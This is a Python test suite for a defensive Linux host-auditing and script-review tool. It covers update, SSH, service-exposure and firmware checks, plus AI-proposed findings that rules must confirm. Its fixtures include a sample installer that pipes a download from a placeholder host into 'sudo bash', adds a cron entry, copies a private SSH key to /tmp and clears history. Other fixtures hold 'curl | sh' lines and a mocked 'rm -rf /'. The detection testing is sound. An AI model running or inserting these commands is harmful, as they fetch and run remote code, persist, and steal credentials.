"""v5.6.0: quick host analysis with step-by-step fixes, AI leads (the AI proposes, a tool confirms), the SLM service name,
hand-written reasons for every provision cited."""
import json
import os
import stat
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402

ROOT = os.path.join(os.path.dirname(__file__), "..")
REFS = json.load(open(os.path.join(ROOT, "rules", "references.json"), encoding="utf-8"))["refs"]
APT = ("Inst openssl [3.0.13-0ubuntu3.4] (3.0.13-0ubuntu3.5 Ubuntu:24.04/noble-security [amd64])\n"
       "Inst libssl3t64 [3.0.13-0ubuntu3.4] (3.0.13-0ubuntu3.5 Ubuntu:24.04/noble-security [amd64])\n"
       "Inst firefox [1] (2 linuxmint:22/wilma [amd64])\n")
SS = ('tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=900,fd=3))\n'
      'tcp   LISTEN 0 4096 127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=500,fd=14))\n'
      'udp   UNCONN 0 0 0.0.0.0:68 0.0.0.0:* users:(("dhclient",pid=600,fd=6))\n'
      'udp   UNCONN 0 0 [::]:5353 [::]:* users:(("avahi-daemon",pid=700,fd=12))\n'
      'tcp   LISTEN 0 128 [::1]:631 [::]:* users:(("cupsd",pid=800,fd=7))\n')


def make(tmp, files=(), dirs=()):
    for d in dirs:
        os.makedirs(tmp / d.lstrip("/"), exist_ok=True)
    for path, text in files:
        p = tmp / path.lstrip("/")
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return tmp


def probe(tmp, outputs=None, euid=1000, now=None):
    outputs = outputs or {}

    def run(cmd):
        return next((v for k, v in outputs.items() if k in " ".join(cmd)), "")
    return cs.HostProbe(root=str(tmp), runner=run, user="root", euid=euid, now=now or time.time())


def test_catalogue_is_valid_and_every_command_is_complete():
    data = cs.load_host_checks()
    assert {c["check"] for c in data["checks"]} == set(cs.HOST_CHECKS)
    assert cs.host_problems(data, REFS) == []
    bad = {"checks": [{"id": "HST-X", "check": "nope", "severity": "huge", "refs": ["XX-1"],
                       "fix": [{"title": "t", "cmd": "curl http://x | sh"}]}]}
    probs = cs.host_problems(bad, REFS)
    assert any("unknown check" in p for p in probs) and any("severity" in p for p in probs)
    assert any("XX-1" in p for p in probs) and any("dangerous" in p for p in probs) and any("needs why" in p for p in probs)


def test_every_provision_cited_anywhere_has_a_written_reason():
    by_ref = json.load(open(os.path.join(ROOT, "rules", "learn", "citations.json"), encoding="utf-8"))["by_ref"]
    table = cs.load_references()
    need = set()
    for _kind, _obj, refs in cs.citable_objects().values():
        need |= {rid for *_x, rid in cs.related_provisions(refs, "PT", table)}
    for c in cs.load_host_checks()["checks"]:
        need |= {rid for *_x, rid in cs.related_provisions(c["refs"], "PT", table)}
    assert sorted(need - set(by_ref)) == []


def test_security_updates_count_days_from_first_seen(tmp_path):
    state, t0 = {}, time.time()
    st, ev, extra = cs._hc_secupdates(probe(tmp_path, {"apt-get": APT}, now=t0), state)[0]
    assert st == "FAIL" and "2 security update(s)" in ev and set(state["pending_security"]) == {"openssl", "libssl3t64"}
    st, ev, extra = cs._hc_secupdates(probe(tmp_path, {"apt-get": APT}, now=t0 + 3 * 86400), state)[0]
    assert "3 day(s) ago" in ev and extra["days"] == 3.0
    st, ev, _ = cs._hc_secupdates(probe(tmp_path, {"apt-get": "Inst firefox [1] (2 linuxmint:22/wilma [amd64])\n"}), state)[0]
    assert st == "PASS" and state["pending_security"] == {}
    assert cs._hc_secupdates(probe(tmp_path, {}), {})[0][0] == "UNKNOWN"


def test_lists_reboot_ssh_secure_boot_and_firmware(tmp_path):
    t = make(tmp_path, files=[("/var/lib/apt/lists/x_InRelease", "x"), ("/var/run/reboot-required", "*** restart\n"),
                              ("/var/run/reboot-required.pkgs", "linux-image-6.8\n"), ("/usr/sbin/sshd", ""),
                              ("/etc/ssh/sshd_config.d/10-x.conf", "PermitRootLogin yes\n"), ("/etc/ssh/sshd_config", "PermitRootLogin no\n")],
             dirs=["/sys/firmware/efi"])
    os.utime(t / "var/lib/apt/lists/x_InRelease", (time.time() - 10 * 86400,) * 2)
    p = probe(t, {"mokutil": "SecureBoot disabled\n"})
    assert cs._hc_aptlists(p, {})[0][0] == "FAIL" and "10 day(s)" in cs._hc_aptlists(p, {})[0][1]
    assert cs._hc_reboot(p, {})[0][0] == "FAIL" and "linux-image-6.8" in cs._hc_reboot(p, {})[0][1]
    st, ev, _ = cs._hc_sshroot(p, {})[0]
    assert st == "FAIL" and "10-x.conf" in ev                           # the first file sshd reads wins
    assert cs._hc_secureboot(p, {})[0][0] == "FAIL"
    assert cs._hc_firmware(p, {})[0][0] == "FAIL"                       # fwupd not installed
    make(t, files=[("/usr/bin/fwupdmgr", "")])
    assert cs._hc_firmware(probe(t, {"fwupdmgr": "Host Security ID: HSI:1! (v1.9.16)\n"}), {})[0][:1] == ("PASS",)
    assert cs._hc_firmware(probe(t, {"fwupdmgr": "Host Security ID: HSI:0 (v1.9.16)\n"}), {})[0][0] == "FAIL"


def test_exposed_services_skip_loopback_and_dhcp_clients(tmp_path):
    t = make(tmp_path, files=[("/proc/900/cgroup", "0::/system.slice/ssh.service\n")])
    items = cs._hc_exposed(probe(t, {"ss": SS}), {})
    progs = {e["program"]: (st, ev, e) for st, ev, e in items}
    assert set(progs) == {"sshd", "avahi-daemon"}
    st, ev, e = progs["sshd"]
    assert st == "FAIL" and "tcp/22" in ev and e["unit"] == "ssh.service" and e["severity"] == "medium"
    make(t, files=[("/usr/sbin/ufw", ""), ("/etc/ufw/ufw.conf", "ENABLED=yes\n"), ("/etc/default/ufw", 'DEFAULT_INPUT_POLICY="DROP"\n')])
    items = cs._hc_exposed(probe(t, {"ss": SS}), {})
    assert all(e["severity"] == "low" and "refuses incoming" in ev for _, ev, e in items)
    assert cs._hc_exposed(probe(t, {"ss": 'tcp LISTEN 0 1 127.0.0.1:8085 0.0.0.0:* users:(("llama-server",pid=1,fd=3))\n'}), {})[0][0] == "PASS"


def test_software_outside_apt_and_unmanaged_programs(tmp_path):
    t = make(tmp_path, files=[("/usr/bin/flatpak", ""), ("/root/Applications/Tool.AppImage", "x"),
                              ("/usr/local/bin/mytool", "#!/bin/sh\n"), ("/usr/local/bin/libx.so.1", "x"),
                              ("/root/.local/lib/python3.12/site-packages/requests-2.32.dist-info/METADATA", "x")])
    for f in ("usr/local/bin/mytool", "usr/local/bin/libx.so.1"):
        os.chmod(t / f, 0o755)
    st, ev, _ = cs._hc_nonapt(probe(t, {"flatpak": "org.mozilla.firefox\norg.gimp.GIMP\n"}), {})[0]
    assert st == "INFO" and "Flatpak 2" in ev and "Tool.AppImage" in ev and "requests" in ev
    st, ev, extra = cs._hc_unmanaged(probe(t), {})[0]
    assert st == "FAIL" and "/usr/local/bin/mytool" in ev and "libx.so" not in ev and extra["path"] == "/usr/local/bin/mytool"


def test_analysis_gives_findings_steps_euros_and_saves_privately(tmp_path, monkeypatch):
    t = make(tmp_path, files=[("/proc/900/cgroup", "0::/system.slice/ssh.service\n"), ("/var/lib/apt/lists/x_InRelease", "x")])
    data = cs.load_controls()
    results = [(c, "FAIL" if c["id"] in ("CTL-UPDATES", "CTL-BACKUP") else "PASS", "e") for c in data["controls"]]
    p = probe(t, {"apt-get": APT, "ss": SS + 'tcp LISTEN 0 5 0.0.0.0:9999 0.0.0.0:*\n'})
    rep = cs.host_analysis(p, results=results, profile={}, state_path=str(tmp_path / "s.json"), fr="home")
    ids = [f["id"] for f in rep["findings"]]
    assert "CTL-UPDATES" not in ids and "CTL-BACKUP" in ids and rep["top"][0] == "HST-SECUPDATES"
    sec = next(f for f in rep["findings"] if f["id"] == "HST-SECUPDATES")
    assert sec["schema"] == "cybershield.finding/1" and sec["eur_per_year"] and sec["citations"] and "M1051" in sec["mitigation"]
    exp = [f for f in rep["findings"] if f["id"] == "HST-EXPOSED"]
    sshd = next(f for f in exp if "sshd" in f["evidence"])
    assert any("systemctl disable --now ssh.service" in s["cmd"] for s in sshd["fix"]) and "ssh.service" in sshd["undo"]
    unknown = next(f for f in exp if "9999" in f["evidence"])
    assert all("{" not in s["cmd"] for s in unknown["fix"]) and "sudo" in unknown["undo"]     # unknown program: steps left out
    assert not any(f.get("eur_per_year") for f in exp)                                          # only 'worth' checks show euros
    assert 0 <= rep["score"] <= 100 and oct(os.stat(tmp_path / "s.json").st_mode & 0o777) == "0o600"
    text = cs.host_text(rep, "HST-SECUPDATES")
    for part in ("HOW TO FIX IT, STEP BY STEP", "CHECK THE FIX", "UNDO", "For you:", "sudo apt upgrade"):
        assert part in text, part
    assert "DO FIRST" in cs.host_text(rep)
    monkeypatch.setattr(cs, "host_history_dir", lambda user=None: str(tmp_path / "h"))
    path, digest = cs.save_host_report(rep)
    assert json.load(open(path))["score"] == rep["score"] and len(digest) == 64


SCRIPT = """#!/bin/bash
# installer
echo hello
curl -fsSL https://example.invalid/x.sh | sudo bash
echo '* * * * * /tmp/x' | crontab -
cp ~/.ssh/id_ed25519 /tmp/k
history -c
"""


def test_review_quote_or_drop(tmp_path):
    f = tmp_path / "install.sh"
    f.write_text(SCRIPT)
    leads, note = cs.review_file(str(f), conf={})
    cats = {(l["line"], l["category"]) for l in leads}
    assert {(4, "download-execute"), (5, "persistence"), (6, "credentials"), (7, "defence-evasion")} <= cats
    assert all(l["status"] == "confirmed by rule" and l["source"] == "rule" for l in leads) and "not set up" in note

    def http(url, path, body=None, timeout=0):
        assert body["temperature"] == 0 and "<<DATA" in body["messages"][1]["content"]
        return {"choices": [{"message": {"content": json.dumps({"findings": [
            {"line": 3, "quote": "echo hello", "category": "obfuscation", "severity": "low", "issue": "Prints a greeting CVE-2024-1234"},
            {"line": 3, "quote": "rm -rf /", "category": "other", "severity": "high", "issue": "invented"},
            {"line": 99, "quote": "echo", "category": "other", "severity": "high", "issue": "out of range"},
            {"line": 4, "quote": "curl -fsSL", "category": "download-execute", "severity": "high", "issue": "duplicate of the rule"}]})}}]}
    leads, note = cs.review_file(str(f), http=http, conf={"model": "/m.gguf", "model_sha256": "ab" * 32})
    ai = [l for l in leads if l["source"] == "ai"]
    assert len(ai) == 1 and ai[0]["line"] == 3 and ai[0]["status"] == "lead" and "CVE" not in ai[0]["issue"]
    assert "1 proposal(s) kept, 2 dropped" in note
    bin_ = tmp_path / "b"
    bin_.write_bytes(b"\x7fELF\x00\x00")
    assert cs.review_file(str(bin_), conf={})[0] == [] and "binary" in cs.review_file(str(bin_), conf={})[1]


def test_config_patterns_and_leads_lifecycle(tmp_path):
    conf = tmp_path / "sshd_config"
    conf.write_text("# PermitRootLogin yes\nPermitRootLogin yes\nPasswordAuthentication yes\n")
    leads, _ = cs.review_paths([str(tmp_path)], conf={})
    assert [(l["line"], l["category"]) for l in leads] == [(2, "weak-setting"), (3, "weak-setting")]   # comments ignored
    store = str(tmp_path / "leads.jsonl")
    ai = dict(leads[0], id="L-ai1", source="ai", status="lead", category="weak-setting")
    assert cs.record_leads(leads + [ai], store) == 3 and cs.record_leads(leads, store) == 0
    assert cs.decide_lead("L-ai1", "confirmed", "seen it", store)[0] and not cs.decide_lead("L-none", "confirmed", "", store)[0]
    assert not cs.decide_lead("L-ai1", "maybe", "", store)[0]
    got = {l["id"]: l for l in cs.load_leads(store)}
    assert got["L-ai1"]["status"] == "confirmed" and got["L-ai1"]["note"] == "seen it"
    assert cs.lead_precision(got.values()) == {"weak-setting": (1, 0)}
    assert "100%" in cs.leads_text(list(got.values())) and oct(os.stat(store).st_mode & 0o777) == "0o600"


def test_assistant_never_invents_vulnerability_ids():
    src = [("S1", "Host", "openssl security update fixes CVE-2026-1111 (USN-7000-1)")]
    text, n = cs.sanitize_references("Install it: CVE-2026-1111 and USN-7000-1 matter; CVE-2025-9999 too.", src)
    assert n == 1 and "CVE-2026-1111" in text and "USN-7000-1" in text and "CVE-2025-9999" not in text
    assert "Never name a CVE" in cs.ASSISTANT_SYSTEM


def test_slm_service_name_and_migration(tmp_path, monkeypatch):
    monkeypatch.setattr(cs.os, "geteuid", lambda: 1000)
    model, server, units = tmp_path / "q.gguf", tmp_path / "llama-server", tmp_path / "units"
    model.write_bytes(b"GGUF")
    server.write_text("#!/bin/sh\n")
    server.chmod(0o755)
    units.mkdir()
    (units / "cybershield-llm.service").write_text("[Service]\n")
    calls = []
    ok, lines = cs.assistant_setup(str(model), str(server), 4, runner=lambda c: calls.append(c) or type("R", (), {"returncode": 0})(),
                                   path=str(tmp_path / "a.json"), unit_dir=str(units))
    assert ok and (units / "cybershield-slm.service").exists() and not (units / "cybershield-llm.service").exists()
    assert ["systemctl", "--user", "disable", "--now", "cybershield-llm.service"] in calls
    assert calls[-1][-1] == "cybershield-slm.service" and any("old service name" in l for l in lines)
    assert "small language model" in (units / "cybershield-slm.service").read_text()


def test_subcommands_and_content():
    assert cs.expand_subcommand(["host", "analyse", "quick"]) == ["--host-analyse", "quick"]
    assert cs.expand_subcommand(["host", "review", "x.sh"]) == ["--host-review", "x.sh"]
    assert cs.expand_subcommand(["leads", "confirm", "L-1"]) == ["--lead-confirm", "L-1"]
    assert cs.expand_subcommand(["leads"]) == ["--leads"]
    assert "host.json" in cs.CONTENT_NAMES and cs._version_tuple(cs.__version__) >= cs._version_tuple("5.6.0")
    for f in ("tools/content_pack.py", "tools/build_linux_installer.sh", "linux/install-linux.sh"):
        assert "host.json" in open(os.path.join(ROOT, f), encoding="utf-8").read(), f
    meta = json.load(open(os.path.join(ROOT, "rules", "content.json")))
    assert cs._version_tuple(meta["engine_min"]) >= cs._version_tuple("5.6.0")
    assert stat.S_IMODE(0o600) == 0o600


def test_command_line_paths(tmp_path, monkeypatch, capsys):
    finding = cs.make_finding("host", "HST-REBOOT", "A restart is pending after updates", "FAIL", severity="medium",
                              evidence="a restart is pending for: linux-image", refs=["ISO27001-A.8.8"],
                              extra={"why": "w", "fix": [{"title": "t", "cmd": "systemctl reboot"}], "verify": "v", "undo": "u"})
    rep = {"schema": "cybershield.host/1", "mode": "quick", "when": "2026-12-14T10:00:00Z", "score": 50,
           "findings": [finding], "top": ["HST-REBOOT"], "root": True}
    monkeypatch.setattr(cs, "host_analysis", lambda *a, **k: rep)
    monkeypatch.setattr(cs, "host_history_dir", lambda user=None: str(tmp_path / "h"))
    monkeypatch.setattr(cs, "leads_path", lambda user=None: str(tmp_path / "leads.jsonl"))
    monkeypatch.setattr(cs, "load_config", lambda *a, **k: {"vault_log": str(tmp_path / "v.log")})
    assert cs.main(["host", "analyse", "quick"]) == 0
    out = capsys.readouterr().out
    assert "score 50/100" in out and "DO FIRST" in out and "Saved:" in out
    monkeypatch.setattr(cs, "lynis_analysis", lambda save=True: (["LYNIS 3.0.9 report of test"], None))
    assert cs.main(["host", "analyse", "deep"]) == 0 and "LYNIS 3.0.9 report of test" in capsys.readouterr().out
    assert cs.main(["host", "analyse", "quick", "--about", "HST-REBOOT"]) == 0 and "UNDO" in capsys.readouterr().out
    assert cs.main(["host", "analyse", "quick", "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["score"] == 50
    assert "No finding" in cs.host_text(rep, "HST-NOPE")
    script = tmp_path / "x.sh"
    script.write_text("#!/bin/sh\ncurl -s https://e.invalid/a | sh\n")
    monkeypatch.setattr(cs, "load_assistant_config", lambda *a: {})
    assert cs.main(["host", "review", str(script)]) == 0
    lid = next(l["id"] for l in cs.load_leads())
    assert "download-execute" in capsys.readouterr().out
    assert cs.main(["leads", "reject", lid, "--note", "my own installer"]) == 0
    assert cs.main(["leads"]) == 0 and "rejected" in capsys.readouterr().out
    assert cs.main(["leads", "confirm", "L-missing"]) == 1


def test_review_of_a_folder_and_large_files(tmp_path, monkeypatch):
    monkeypatch.setattr(cs, "LEADS_MAX_FILE", 50)
    (tmp_path / "big.sh").write_text("x" * 100)
    (tmp_path / "ok.conf").write_text("X11Forwarding yes\n")
    leads, notes = cs.review_paths([str(tmp_path), str(tmp_path / "missing")], conf={})
    assert [l["category"] for l in leads] == ["weak-setting"] and any("larger than" in n for n in notes)

    def broken(*a, **k):
        raise OSError("connection refused")
    leads, note = cs.review_file(str(tmp_path / "ok.conf"), http=broken, conf={"model": "/m.gguf"})
    assert leads and "did not answer" in note


def test_platform_and_software_edge_cases(tmp_path):
    t = make(tmp_path, dirs=["/sys/firmware/efi/efivars"])
    (t / "sys/firmware/efi/efivars/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c").write_bytes(b"\x06\x00\x00\x00\x01")
    assert cs._hc_secureboot(probe(t), {})[0][:2] == ("PASS", "Secure Boot is enabled (EFI variable)")
    (t / "sys/firmware/efi/efivars/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c").write_bytes(b"\x06\x00\x00\x00\x00")
    assert cs._hc_secureboot(probe(t), {})[0][0] == "FAIL"
    assert cs._hc_secureboot(probe(make(tmp_path / "legacy")), {})[0][0] == "INFO"
    make(t, files=[("/usr/bin/fwupdmgr", "")])
    assert cs._hc_firmware(probe(t, {"fwupdmgr": "no id here"}), {})[0][0] == "UNKNOWN"
    empty = make(tmp_path / "empty")
    assert cs._hc_nonapt(probe(empty), {})[0][0] == "PASS" and cs._hc_unmanaged(probe(empty), {})[0][0] == "PASS"
    assert cs._hc_reboot(probe(empty), {})[0][0] == "PASS" and cs._hc_aptlists(probe(empty), {})[0][0] == "FAIL"
    assert cs._hc_sshroot(probe(empty), {})[0][1] == "no SSH server is installed"
    assert cs._hc_exposed(probe(empty, {}), {})[0][0] == "UNKNOWN"
    assert cs._addr_port("[fe80::1]%eth0:546") == ("fe80::1", 546) and cs._addr_port("*:5353") == ("*", 5353)
    assert cs._is_loopback("::1") and not cs._is_loopback("*")
